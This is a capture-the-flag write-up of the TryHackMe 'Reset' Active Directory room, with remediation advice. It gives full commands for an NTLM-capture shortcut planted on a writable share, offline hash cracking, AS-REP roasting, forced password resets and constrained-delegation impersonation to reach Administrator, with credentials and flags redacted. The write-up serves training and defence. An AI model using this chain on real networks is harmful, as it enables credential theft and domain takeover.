# Reset Challenge

![Banner](./../IMAGES/reset_img.png?raw=true)

**Category:** *Standalone Challenge* | **Section:** *[TryHackMe Challenges](https://tryhackme.com/challenges)* | **Challenge:** *[Reset](https://tryhackme.com/room/resetui)*

> [!IMPORTANT]
>
> **Working writeup notice:** This was a working and verified writeup at the time of writing on **1 December 2026**.
>
> **Spoiler warning:** The full method is documented below. Live addresses, credentials, hashes, account names and exact flags are redacted.
>
> **Lab setup:** I used my own Kali Linux VM in VMware Workstation, connected to the TryHackMe VPN. Commands were run as `root` from `/tmp/VK/` unless stated otherwise.
>
> The following placeholders are used throughout:
>
> - `<TARGET_IP>` represents the dynamically allocated target address.
> - `<TUN0_IP>` represents the IP address assigned to the Kali Linux `tun0` interface.
> - `<REDACTED>` represents credentials, account names, hashes, sensitive file contents and other challenge giveaways.
> - `THM{....}` represents a redacted TryHackMe flag.
>
> The locally configured alias `reset.thm` remains visible. Domain-specific names are withheld. Replace placeholders with the values allocated to your own lab before using the examples.
>
> **Licence:** Unless otherwise stated, documentation in this repository is licensed under [CC BY 4.0](https://creativecommons.org/licenses/by/4.0/). Original code, where present, is covered by the [MIT Licence](https://opensource.org/license/mit/).

## About TryHackMe

The TryHackMe team and the wider cyber security community make it possible to practise techniques and understand the associated defensive controls in an authorised environment.

[TryHackMe](https://tryhackme.com/) provides practical cyber security rooms in controlled environments. Reset is a standalone Active Directory challenge with a user flag and a root flag. This account follows the order in which I reached them during the lab (TryHackMe, n.d., [https://tryhackme.com/room/resetui](https://tryhackme.com/room/resetui)).

## Lab Summary

The target was a Windows domain controller. Anonymous access to an SMB share exposed onboarding material. A directory creation and removal test demonstrated that the share was not read-only; the later shortcut upload documented below confirmed file-write access. A shortcut placed in that share caused a scheduled account to authenticate to my Kali VM. I captured its NetNTLMv2 challenge-response, recovered the password offline and connected through WinRM to find the **user flag**.

With an authenticated account, I identified a user without Kerberos pre-authentication, cracked that user's AS-REP hash, and mapped Active Directory permissions in BloodHound. Three account-control steps led to an account with constrained delegation to the target's CIFS service. I used an impersonated service ticket to open an Administrator shell and read the **root flag**. The broad route matches the preferred Reset walkthrough, with commands and outcomes below taken from this lab session (0xb0b, n.d., [https://0xb0b.gitbook.io/writeups/tryhackme/2024/reset](https://0xb0b.gitbook.io/writeups/tryhackme/2024/reset)).

The successful attack chain involved:

1. Confirming VPN connectivity, routing and local hostname resolution.
2. Enumerating the Domain Controller and confirming WinRM availability.
3. Identifying the anonymously accessible SMB share and inspecting onboarding documents.
4. Checking anonymous RPC, LDAP and SMB permissions.
5. Demonstrating the authentication exposure associated with automated file processing.
6. Recovering the initial account password and obtaining the user flag through WinRM.
7. Identifying a Kerberos pre-authentication weakness and recovering a second account password.
8. Analysing excessive Active Directory permissions and delegation relationships.
9. Establishing administrative access and recovering the root flag.

Confirmed lab details used during the walkthrough:

| Lab detail | Observed value |
| --- | --- |
| Target | `<TARGET_IP>` |
| Kali VPN interface | `tun0` at `<TUN0_IP>` |
| Local hostname | `reset.thm` |
| Working directory | `/tmp/VK/` |
| Domain and target computer name | `<REDACTED>` |
| Flag order | User, then root |
| Kali shell | `root` |
| Virtualisation | VMware Workstation |
| Target operating system identification | Windows 10 / Server 2019, build 17763 x64 |

## Tools Used

| Tool | Purpose in this room |
| --- | --- |
| `ip`, `getent`, `ping` | Check the VPN route, tunnel address, hostname and reachability |
| Nmap | Identify exposed TCP services |
| `smbclient` and NetExec (`nxc`) | List shares, access onboarding files and check credentials |
| `rpcclient` and `ldapsearch` | Test anonymous RPC and LDAP access and confirm directory metadata |
| `ss`, `command -v` and `find` | Check local listeners and existing tool installations |
| `pdftotext` | Extract readable text from the downloaded PDFs |
| `ntlm_theft.py` | Generate a Windows shortcut pointing to the Kali VPN address |
| Responder | Capture the induced NetNTLMv2 challenge-response |
| Hashcat | Test the captured NetNTLMv2 and AS-REP hashes offline |
| Evil-WinRM | Open the initial authenticated PowerShell shell |
| Impacket `GetNPUsers`, `getST` and `wmiexec` | Enumerate AS-REP candidates, request a service ticket and use it |
| BloodHound and Neo4j | Collect and inspect Active Directory relationships |
| Samba `net rpc password` | Exercise the observed password-change permissions |

No custom Python or shell scripts were created. `ntlm_theft.py` was an existing third-party tool installed at `/opt/ntlm_theft/`. Only its `lnk` generation option was needed (Greenwolf, n.d., [https://github.com/Greenwolf/ntlm_theft](https://github.com/Greenwolf/ntlm_theft)).

## Initial Enumeration

### VPN, Routing and the Local Hosts File

I first added the room-specific alias to the Kali hosts file, then checked the VPN route, tunnel address, name resolution and connectivity. This distinguished a routing or name-resolution problem from a problem with the target service.

```bash
echo '<TARGET_IP> reset.thm' | tee -a /etc/hosts
```

```bash
ip route get <TARGET_IP>
ip -br address show tun0
getent hosts reset.thm
ping -c 4 reset.thm
```

```text
<TARGET_IP> via <REDACTED> dev tun0 src <TUN0_IP>
tun0 UP <TUN0_IP>/<REDACTED>
<TARGET_IP> reset.thm
4 packets transmitted, 4 received, 0% packet loss
Average round-trip time: 27.790 ms
```

The local mapping resolved correctly. A later mapping for the domain controller’s fully qualified name and domain was also added after LDAP confirmed those names. The alias `reset.thm` was retained.

> [!TIP]
>
> When using your own Kali VM, `/etc/hosts` matters. The hostname expected by a room may be needed for Kerberos, virtual hosts, redirects or certificates. Old room entries accumulate quickly, so keep the file clear, tidy and focused on the challenge currently in progress. Check for duplicate or stale mappings before troubleshooting a service that appears to be pointing at the wrong machine.

Before removing obsolete entries, retain the standard localhost and system mappings and any entries needed by other active environments. Only remove stale challenge-specific mappings. Keeping the file tidy is preferable to repeatedly appending conflicting addresses for the same hostname.

### Port and Service Discovery

The full TCP scan used service detection and treated the host as online because VPN filtering can affect discovery probes.

```bash
nmap -sV -sT -p- -v --min-rate 100 <TARGET_IP> -Pn
```

The initial scan took 654.17 seconds and identified 19 open TCP ports. The remaining 65,516 ports were reported as filtered.

| TCP port | Service reported by Nmap |
| --- | --- |
| 53 | DNS - Simple DNS Plus |
| 88 | Microsoft Windows Kerberos |
| 135 | Microsoft Windows RPC |
| 139 | NetBIOS session service |
| 389 | Active Directory LDAP |
| 445 | Microsoft-DS / SMB |
| 464 | Kerberos password change port (tentative identification) |
| 593 | Microsoft RPC over HTTP 1.0 |
| 636 | TCP wrapped |
| 3268 | Active Directory Global Catalogue LDAP |
| 3269 | TCP wrapped |
| 3389 | Microsoft Terminal Services / RDP |
| 9389 | .NET Message Framing |
| 49669, 49671, 49673, 49675, 49698, 49744 | Microsoft Windows RPC |

The combination of DNS, Kerberos, LDAP and the Global Catalogue identified the machine as an Active Directory domain controller. Port 5985 was not reported as open during the initial scan, so I checked the two usual WinRM ports separately rather than assuming the service was unavailable.

```bash
nmap -Pn -sT -sV -p 5985,5986 <TARGET_IP>
```

```text
5985/tcp open     http    Microsoft HTTPAPI httpd 2.0
5986/tcp filtered wsmans
```

Service detection identified a Windows Active Directory domain controller. The domain name and computer name are redacted because they are specific to this room.

### Anonymous SMB and Onboarding Material

An anonymous share listing showed an accessible `Data` share.

```bash
smbclient -L //<TARGET_IP> -N
smbclient //<TARGET_IP>/Data -N -c 'ls'
smbclient //<TARGET_IP>/Data -N -c 'cd onboarding; ls'
```

The share listing returned the following entries:

| Share | Description |
| --- | --- |
| `ADMIN$` | Remote administration |
| `C$` | Default administrative drive share |
| `Data` | Non-standard data share |
| `IPC$` | Remote IPC |
| `NETLOGON` | Logon server share |
| `SYSVOL` | Logon server share |

The subsequent SMB1 workgroup discovery returned `NT_STATUS_RESOURCE_NAME_NOT_FOUND`. This did not invalidate the successful SMB share listing or access to `Data`.

The `onboarding` directory held a small text file and two PDFs. Their names changed periodically, so I downloaded the files as a group instead of relying on one remote filename.

```bash
mkdir -p /tmp/VK/onboarding
smbclient //<TARGET_IP>/Data -N -c 'cd onboarding; lcd /tmp/VK/onboarding; prompt OFF; mget *'
```

I checked the downloads with:

```bash
ls -lh /tmp/VK/onboarding/
```

| Download | Observed size |
| --- | ---: |
| `<REDACTED>.txt` | 521 bytes |
| `<REDACTED>.pdf` | 3,032,659 bytes |
| `<REDACTED>.pdf` | 4,700,896 bytes |

All three transfers succeeded. The filenames had changed since the initial listing, while the file sizes matched.

The text file contained a lab onboarding password, and one PDF contained a sample employee name. Both values are withheld here. The PDFs were ordinary documents. I extracted their text with `pdftotext`, rather than decoding an encoded secret.

```bash
cat /tmp/VK/onboarding/*.txt
pdftotext /tmp/VK/onboarding/<REDACTED>.pdf - | head -n 80
```

The first PDF, *The Art of Effective User Onboarding*, contained a sample welcome email naming an employee and repeating the initial password. The second PDF, *Navigating Company Policies: Understanding Guidelines and Examples*, contained no additional obvious credentials in the extracted text.

The initial password was not validated against an account in the recorded investigation. It was not the route used to establish initial access.

### Anonymous RPC and NetExec Checks

```bash
rpcclient -U '' -N <TARGET_IP> -c 'enumdomusers'
nxc --version
nxc smb <TARGET_IP> -u '' -p '' --shares
```

The RPC request returned `NT_STATUS_ACCESS_DENIED`. NetExec 1.5.1 identified the Windows build, enabled SMB signing and accepted null authentication, but its share-permission enumeration returned `STATUS_ACCESS_DENIED`. This did not negate the successful directory listing and file downloads with `smbclient`.

### Verifying SMB Directory Permissions

Rather than modifying an existing document, I created a temporary directory, listed the share to confirm that it existed, then removed the test directory and verified its removal.

```bash
smbclient //<TARGET_IP>/Data -N -c 'cd onboarding; mkdir VK_permission_test'
smbclient //<TARGET_IP>/Data -N -c 'cd onboarding; ls'
smbclient //<TARGET_IP>/Data -N -c 'cd onboarding; rmdir VK_permission_test'
smbclient //<TARGET_IP>/Data -N -c 'cd onboarding; ls'
```

Both the creation and deletion commands completed without errors. The directory appeared in the first listing and was absent from the final listing. No original onboarding documents were changed during this test.

### LDAP RootDSE and Hostname Resolution

```bash
ldapsearch -x -H ldap://<TARGET_IP> -s base -b "" defaultNamingContext dnsHostName rootDomainNamingContext
```

The RootDSE query returned a successful result, the domain controller's fully qualified DNS name and the default and root naming contexts. The room-specific values are redacted.

```text
rootDomainNamingContext: <REDACTED>
dnsHostName: <REDACTED>
defaultNamingContext: <REDACTED>
result: 0 Success
```

I added the confirmed domain names to the hosts file and verified the mappings, retaining `reset.thm`.

```bash
echo '<TARGET_IP> <REDACTED> <REDACTED>' >> /etc/hosts
getent hosts reset.thm <REDACTED> <REDACTED>
```

Anonymous directory-user enumeration returned LDAP operations error `000004DC`, indicating that a successful authenticated bind was required. The RootDSE result therefore did not imply unrestricted access to domain objects.

### Local Tool Verification

Before proceeding, I checked for the existing tools rather than reinstalling them.

```bash
command -v responder ntlm_theft ntlm_theft.py pipx
find /opt /usr/share /tmp/VK /root -iname 'ntlm_theft.py' 2>/dev/null
python3 /opt/ntlm_theft/ntlm_theft.py --help
responder --help
ss -lntup | grep -E ':(139|445)\b'
```

The script was located at `/opt/ntlm_theft/ntlm_theft.py`, and Responder was installed at `/usr/sbin/responder`. Both help menus loaded. Python reported a non-fatal invalid escape sequence warning; no missing dependency error was shown. The listener check returned no output before Responder was started.

## Exploits

### Capturing an Authentication Attempt from the Writable Share

The onboarding files were being renamed or replaced between visits, suggesting regular automated access. The writable directory gave me a place to leave a Windows shortcut that referred to my VPN address. `ntlm_theft.py` generated the shortcut without any custom script development.

```bash
cd /tmp/VK/
python3 /opt/ntlm_theft/ntlm_theft.py -g lnk -s <TUN0_IP> -f reset
```

The generated file was `/tmp/VK/reset/reset.lnk`. I started Responder on `tun0`, then uploaded the shortcut to the anonymous share from a second terminal.

```bash
responder -I tun0 -v
```

```bash
smbclient //<TARGET_IP>/Data -N -c 'cd onboarding; put /tmp/VK/reset/reset.lnk reset.lnk'
```

Responder recorded repeated SMB NetNTLMv2 challenge-response exchanges from `<TARGET_IP>` for an account shown here as `<REDACTED>`. This was authentication material, not a plaintext password. The captures were written to a target-specific log.

```text
[SMB] NTLMv2-SSP Client   : <TARGET_IP>
[SMB] NTLMv2-SSP Username : <REDACTED>
[SMB] NTLMv2-SSP Hash     : <REDACTED>
```

Hashcat mode `5600` tested the captured responses against the local `rockyou.txt` wordlist. It recovered the account password, shown here as `<REDACTED>`. The session reported all 43 captured responses cracked. This was offline password recovery, not decoding of an encoded value (Hashcat, n.d., [https://hashcat.net/wiki/doku.php?id=example_hashes](https://hashcat.net/wiki/doku.php?id=example_hashes)).

```bash
hashcat -m 5600 -a 0 /usr/share/responder/logs/SMB-NTLMv2-SSP-<TARGET_IP>.txt /usr/share/wordlists/rockyou.txt
```

### Question 1 - User Flag (Discovered First)

The recovered account authenticated to WinRM on the target. The remote shell's `whoami` check confirmed that the session belonged to the captured user. Listing that user's desktop revealed `user.txt`.

```bash
evil-winrm -i <TARGET_IP> -u '<REDACTED>' -p '<REDACTED>'
```

```powershell
whoami
Get-ChildItem C:\Users\<REDACTED>\Desktop
type C:\Users\<REDACTED>\Desktop\user.txt
```

```text
User flag: THM{....}
```

**Answer:** `THM{....}`

The first question was answered at this point. The remaining work began only after the user flag had been found.

### AS-REP Roasting and a Second Account

With the first account's credentials, Impacket listed three domain users configured without Kerberos pre-authentication. Their names are redacted. One was selected for a password-recovery attempt, and `GetNPUsers` saved its AS-REP response locally (Fortra, n.d., [https://github.com/fortra/impacket/blob/master/examples/GetNPUsers.py](https://github.com/fortra/impacket/blob/master/examples/GetNPUsers.py)).

```bash
impacket-GetNPUsers '<REDACTED>/<REDACTED>:<REDACTED>' -dc-ip <TARGET_IP>
impacket-GetNPUsers '<REDACTED>/<REDACTED>' -no-pass -dc-ip <TARGET_IP> -outputfile /tmp/VK/<REDACTED>.asrep
```

```text
$krb5asrep$23$<REDACTED>
```

The `$krb5asrep$23$` prefix identified Kerberos AS-REP etype 23. Hashcat mode `18200` recovered that account's password from `rockyou.txt` (Hashcat, 2018, [https://hashcat.net/forum/thread-7983.html](https://hashcat.net/forum/thread-7983.html)).

```bash
hashcat -m 18200 -a 0 /tmp/VK/<REDACTED>.asrep /usr/share/wordlists/rockyou.txt
```

```text
Status: Cracked
Recovered: 1/1
Password: <REDACTED>
```

### BloodHound Path and Password Changes

BloodHound's Python collector used the recovered account to gather users, groups, computers and access-control relationships. The target was supplied as the DNS server, which avoided the name-resolution problem described in the preferred walkthrough.

```bash
bloodhound-python -d '<REDACTED>' -u '<REDACTED>' -p '<REDACTED>' -dc '<REDACTED>' -c all -ns <TARGET_IP>
neo4j start
bloodhound
```

The collection completed in about 16 seconds and found 42 users, 55 groups and one computer. The resulting JSON files were imported into BloodHound. Pathfinding and the relationship details confirmed this sequence.

| From | Relationship | To | Lab action |
| --- | --- | --- | --- |
| Cracked AS-REP account `<REDACTED>` | `GenericAll` | Account `<REDACTED>` | Set the next account's password |
| First controlled account `<REDACTED>` | `ForceChangePassword` | Account `<REDACTED>` | Set the next account's password |
| Second controlled account `<REDACTED>` | `ForceChangePassword` | Delegation account `<REDACTED>` | Set the next account's password |

Samba's `net rpc password` was used once per confirmed edge. Each change returned without an error, and an SMB login check with NetExec confirmed the new password before moving to the next account. The same redacted example below represents that repeated operation, with the appropriate source and target account substituted each time (Samba Team, n.d., [https://www.samba.org/samba/docs/current/man-html/net.8.html](https://www.samba.org/samba/docs/current/man-html/net.8.html)).

```bash
net rpc password '<REDACTED>' '<REDACTED>' -U '<REDACTED>%<REDACTED>' -I <TARGET_IP> -S '<REDACTED>'
nxc smb <TARGET_IP> -u '<REDACTED>' -p '<REDACTED>' -d '<REDACTED>'
```

```text
[+] <REDACTED>\<REDACTED>:<REDACTED>
```

### Delegation and Administrator Shell

The final controlled account could delegate to the target's CIFS service. Impacket `getST` used its confirmed password to request a service ticket while impersonating `Administrator`. It saved the ticket as a `.ccache` file (Fortra, n.d., [https://github.com/fortra/impacket/blob/master/examples/getST.py](https://github.com/fortra/impacket/blob/master/examples/getST.py)).

```bash
impacket-getST -dc-ip <TARGET_IP> -spn 'cifs/<REDACTED>' -impersonate Administrator '<REDACTED>/<REDACTED>:<REDACTED>'
```

```text
[*] Impersonating Administrator
[*] Requesting S4U2self
[*] Requesting S4U2Proxy
[*] Saving ticket in <REDACTED>.ccache
```

The first `wmiexec` attempt failed because `KRB5CCNAME` pointed to a shorter filename that did not exist. Using the saved ticket's exact filename fixed the issue. `wmiexec` opened a shell and `whoami` returned the domain Administrator identity (Fortra, n.d., [https://github.com/fortra/impacket/blob/master/examples/wmiexec.py](https://github.com/fortra/impacket/blob/master/examples/wmiexec.py)).

```bash
KRB5CCNAME='/tmp/VK/<REDACTED>.ccache' impacket-wmiexec -k -no-pass -dc-ip <TARGET_IP> -target-ip <TARGET_IP> '<REDACTED>/Administrator@<REDACTED>'
```

```cmd
whoami
type C:\Users\Administrator\Desktop\root.txt
```

```text
<REDACTED>\administrator
Root flag: THM{....}
```

The root flag was the second and final answer discovered in this room.

### Question 2 - Root Flag (Discovered Second)

**Answer:** `THM{....}`

The Administrator identity was verified before the root flag was read. This completed both room objectives.

### Decoding, Password Recovery and Custom Scripts

No Base64, hexadecimal or other encoded secret was decoded during the investigation. `pdftotext` extracted readable document text; it was not a cryptographic decoding operation. Hashcat performed offline password recovery against captured authentication material, which is distinct from decoding an encoded string. Kerberos ticket material was saved and used as a credential cache, rather than converted into a plaintext password.

No custom `.py` or `.sh` scripts were created. The existing `ntlm_theft.py` utility generated the shortcut; the remaining operations used installed command-line tools and BloodHound. No original script is therefore included in this writeup.

## Full Attack Chain Recap

### 1. VPN and Hostname Preparation
The allocated target and `tun0` addresses were confirmed before scanning. The room hostname `reset.thm` was mapped to `<TARGET_IP>` in `/etc/hosts`, ensuring consistent local hostname resolution from the Kali Linux VM. The VPN route and ping results confirmed connectivity.

### 2. Service Discovery
Nmap identified 19 open TCP ports during the initial scan. DNS, Kerberos, RPC, NetBIOS, LDAP, SMB, RDP and Global Catalogue services indicated a Windows Active Directory Domain Controller. A separate scan confirmed that WinRM was available on port 5985.

### 3. Anonymous SMB Enumeration
The anonymous SMB share listing exposed six shares, including the non-standard `Data` share. Although legacy SMB1 workgroup discovery failed, the `onboarding` directory could still be listed and its files downloaded using `smbclient`.

### 4. Onboarding Document Discovery
A text document and two PDFs were downloaded from the accessible directory. The filenames changed between requests, but the file sizes remained consistent. The text document disclosed an initial password, while text extracted from the first PDF revealed a potential employee name and repeated the same password. The values are withheld:

```text
Potential employee: <REDACTED>
Initial password: <REDACTED>
```

The password was not validated against a domain account during the recorded investigation and was not used to establish initial access.

### 5. Anonymous RPC and NetExec Enumeration
Anonymous RPC user enumeration was denied. NetExec accepted null authentication but could not enumerate share permissions. The earlier successful SMB directory listing and file downloads remained valid despite these restrictions.

### 6. SMB Write Permission Verification
A temporary directory was created in `Data/onboarding`, confirmed through a directory listing and subsequently removed. The final listing verified that the test directory was absent. This confirmed directory creation and deletion permissions without altering the original onboarding documents.

The subsequent LDAP RootDSE query confirmed the domain and Domain Controller names, but searching for user objects required an authenticated bind. The verified names were added to `/etc/hosts` alongside `reset.thm`.

### 7. Authentication Exposure
The existing `ntlm_theft.py` utility and Responder were used during the lab to demonstrate the risk posed by automated access to an anonymously writable share. A Windows shortcut was processed by the target, and Responder recorded NetNTLMv2 challenge-response material associated with a domain account. This material is redacted:

```text
Account: <REDACTED>
NetNTLMv2 response: <REDACTED>
```

### 8. Initial Password Recovery
Hashcat recovered the first account's password from the recorded NetNTLMv2 responses. The session reported 43 recovered responses. This was offline password recovery, not decoding or decryption of an encoded password. Both the account name and password are intentionally withheld.

### 9. Initial WinRM Access
Evil-WinRM opened an authenticated PowerShell session using the recovered account. The `whoami` output confirmed the account identity, and examination of its Desktop directory revealed `user.txt`.

### 10. User Flag
The user flag was the first answer obtained during the challenge. It was read from the authenticated account's Desktop:

```text
THM{....}
```

### 11. Kerberos Pre-authentication Weakness
The authenticated investigation identified three domain accounts configured without Kerberos pre-authentication. An AS-REP response was obtained for one account. The response used Kerberos etype 23, and offline password recovery succeeded for that account.

```text
Account: <REDACTED>
Recovered password: <REDACTED>
```

### 12. Active Directory Relationship Analysis
BloodHound collection identified 42 users, 55 groups and one computer. Inspection of the graph and relationship details revealed excessive account-control permissions, including `GenericAll` and `ForceChangePassword`. The precise account names are omitted from this public writeup.

### 13. Account Control and Delegation Exposure
The lab investigation confirmed that the excessive permissions could be chained across three account-control steps. Authentication checks confirmed the results of the changes. The final account had constrained delegation rights involving the target's CIFS service, exposing a route to administrative access.

### 14. Administrative Access and Ticket Cache Troubleshooting
The delegation weakness resulted in a service ticket for the Administrator identity. The first remote execution attempt failed because the configured Kerberos cache filename did not match the file actually saved. The corrected cache reference resolved that problem, and the remote session reported the Administrator identity.

### 15. Root Flag
The root flag was read from `root.txt` on the Administrator Desktop. This was the second and final answer discovered during the challenge:

```text
THM{....}
```

### 16. Final Objective
Both room objectives were completed. The recorded investigation demonstrated how anonymous share access, authentication exposure, weak account configuration, excessive Active Directory permissions and delegation weaknesses could combine to compromise the Domain Controller.

## Key Lessons

Reset demonstrated several useful penetration-testing and defensive-security lessons:

- Confirm VPN routing and hostname resolution before troubleshooting higher-level services.
- Keep `/etc/hosts` tidy when using a personal Kali Linux VM for TryHackMe rooms. Retain standard system mappings and remove stale challenge-specific entries.
- A full port scan can miss a service during an individual run. A targeted recheck resolved the WinRM discrepancy in this room.
- A failed SMB1 workgroup listing does not necessarily invalidate successful SMB share enumeration.
- Different enumeration tools can produce different results. NetExec share enumeration was denied even though `smbclient` could access the onboarding directory.
- Anonymous LDAP RootDSE access does not imply that anonymous searches of domain user objects are permitted.
- File names in automated processing directories may change between requests. Record the observed behaviour rather than relying on the initial listing.
- Employee onboarding documents should never expose plaintext passwords to unauthenticated users.
- Directory permissions should be validated without modifying existing documents. The temporary-directory test confirmed creation and deletion access and was cleaned up afterwards.
- Share permissions and underlying NTFS permissions both matter when evaluating SMB exposure.
- Automated accounts processing files from untrusted locations can expose authentication material.
- NetNTLMv2 challenge-response material is not a plaintext password and should be treated as sensitive credential material.
- Accounts configured without Kerberos pre-authentication can expose AS-REP material for offline password testing.
- BloodHound edge labels and relationship details must be inspected carefully when evaluating excessive account-control permissions.
- A successful password-change command may be silent; the recorded lab used a separate authentication check to confirm the result.
- Kerberos ticket cache filenames matter. A mismatch between the configured filename and the saved file caused an initial remote execution failure.
- Verify the identity of a remote session and enumerate the relevant directory before assuming the location of a flag.
- Extracting document text with `pdftotext` and recovering passwords with Hashcat are distinct from decoding Base64 or hexadecimal data.
- Reuse existing installed tools where possible. No custom Python or shell scripts were needed for this challenge.
- Public writeups should preserve the method and findings while redacting live addresses, credentials, hashes and exact flags.

The most important lesson was that the compromise depended on several weaknesses being chained together. Anonymous access exposed sensitive onboarding material and an unsafe automated processing location; weak authentication and account configurations exposed credentials; excessive account-control permissions and constrained delegation extended the compromise to the Administrator identity. Addressing any one of these weaknesses can help interrupt the chain, but the environment requires a combination of share security, credential protection and careful Active Directory permission management.

## Remediation Notes

### SMB Share and NTFS Security

- Apply least privilege to both SMB share permissions and the underlying NTFS permissions.
- Remove anonymous and unnecessary guest write access from onboarding directories.
- Review whether unauthenticated read access is required at all.
- Restrict access to employees and service accounts with a documented business requirement.
- Review effective permissions regularly, including inherited access rights.
- Monitor unexpected file creation and directory changes in sensitive shares.
- Retain SMB signing and restrict SMB access to trusted networks. Signing alone does not correct excessive share permissions.

### Automated File Processing Security

- Separate automated processing locations from anonymously accessible directories.
- Limit automated accounts to the minimum permissions required for their assigned task.
- Review the file types that scheduled jobs enumerate, inspect or open.
- Restrict unnecessary outbound SMB connections to untrusted destinations.
- Monitor unexpected network authentication from service and scheduled-task accounts.
- Investigate unexplained shortcut files and other unexpected additions to monitored directories.

### Credential Storage and NTLM Protection

- Do not store plaintext onboarding passwords in shared text documents or PDFs.
- Use an approved, access-controlled credential distribution process.
- Rotate credentials exposed through onboarding documents or authentication captures.
- Require long, unique passwords and avoid reuse between service and administrative accounts.
- Prefer Kerberos authentication where possible and restrict NTLM where operationally feasible.
- Monitor unusual NTLM authentication attempts and connections to unexpected systems.
- Protect authentication logs and other stored credential material from unauthorised access.

### Kerberos Account Security

- Require Kerberos pre-authentication for standard user and service accounts.
- Audit Active Directory for accounts configured with `DONT_REQ_PREAUTH`.
- Remove unnecessary exceptions to pre-authentication requirements.
- Use strong, randomly generated passwords for service accounts and consider managed service accounts where supported.
- Review service account password expiry exemptions and document any operational justification.
- Monitor anomalous Kerberos authentication activity.

### Active Directory Access-Control Permissions

- Audit delegated permissions, including `GenericAll` and `ForceChangePassword` relationships.
- Remove excessive account-control rights and unnecessary inherited permissions.
- Separate routine account management from privileged administration.
- Review permission relationships across multiple accounts, rather than assessing each account in isolation.
- Monitor unexpected password resets and changes to sensitive account permissions.
- Reassess delegated administrative rights after organisational or staffing changes.

### Kerberos Delegation Security

- Review accounts and services configured for constrained delegation.
- Remove delegation where it is no longer required.
- Restrict delegation to the minimum services necessary for the documented business function.
- Protect the credentials of accounts trusted for delegation.
- Review protections against delegation of privileged accounts where operationally appropriate.
- Monitor unusual service-ticket requests and privileged account impersonation.

### WinRM and Administrative Access

- Restrict WinRM and administrative RPC access to approved management hosts and networks.
- Apply host firewalls and network segmentation to limit unnecessary exposure.
- Use dedicated administrative accounts and least-privilege role assignments.
- Monitor remote PowerShell sessions and privileged logons.
- Investigate unexpected remote administrative access to Domain Controllers.
- Protect Kerberos credential caches and other authentication material used for administration.

### Operational Hygiene

- Keep `/etc/hosts` focused on the active challenge while retaining necessary system and other active environment entries.
- Remove obsolete TryHackMe mappings and check for duplicate hostnames before starting a new room.
- Record the target address, local hostname and `tun0` address before enumeration.
- Maintain separate working directories for scan results, downloaded files and lab evidence.
- Validate each stage against the actual output rather than assuming a walkthrough result matches the current lab instance.
- Preserve relevant command output and timestamps for accurate reporting.
- Clean up temporary test files and directories when appropriate.
- Redact live credentials, hashes, account names, dynamic addresses and exact flags before publishing.

## Disclaimer

This writeup is intended solely for education, training and documentation of an authorised TryHackMe lab.

All tools, commands, payloads and post-exploitation techniques described here were used within a controlled environment provided by TryHackMe. Permission to interact with the target was granted by the platform owner and operator as part of the room.

The tools and methods documented in this walkthrough represent one successful approach. They are not the only possible techniques, and alternative tools or workflows may produce the same result.

Never test, scan, exploit or access a system without clear and explicit authorisation from its owner.

---
[!["Buy Me A Coffee"](https://www.buymeacoffee.com/assets/img/custom_images/orange_img.png)](https://buymeacoffee.com/v4l1k4hn)  

**Powered on ☕ made with ❤️ by [V4L1K4HN](https://tryhackme.com/p/V4L1K4HN)**  
⭐ If this project is useful, consider starring it on GitHub.
